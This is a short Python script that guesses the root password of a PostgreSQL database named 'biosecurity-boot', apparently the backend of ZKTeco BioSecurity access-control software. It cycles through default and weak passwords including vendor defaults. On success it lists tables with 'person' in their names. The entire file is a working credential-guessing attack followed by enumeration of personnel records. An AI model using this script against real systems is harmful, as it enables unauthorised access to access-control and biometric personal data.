import psycopg2

passwords = ["", "root", "admin", "Admin123", "123456", "ZKTeco123", "zkteco"]
for pwd in passwords:
    try:
        conn = psycopg2.connect(host='host.docker.internal', port=5442, dbname='biosecurity-boot', user='root', password=pwd, connect_timeout=3)
        print(f"SUCCESS with password: '{pwd}'")
        cur = conn.cursor()
        cur.execute("SELECT table_name FROM information_schema.tables WHERE table_schema='public' AND table_name LIKE '%person%';")
        print("Tables:", cur.fetchall())
        conn.close()
        break
    except Exception as e:
        print(f"Failed with '{pwd}': {e}")
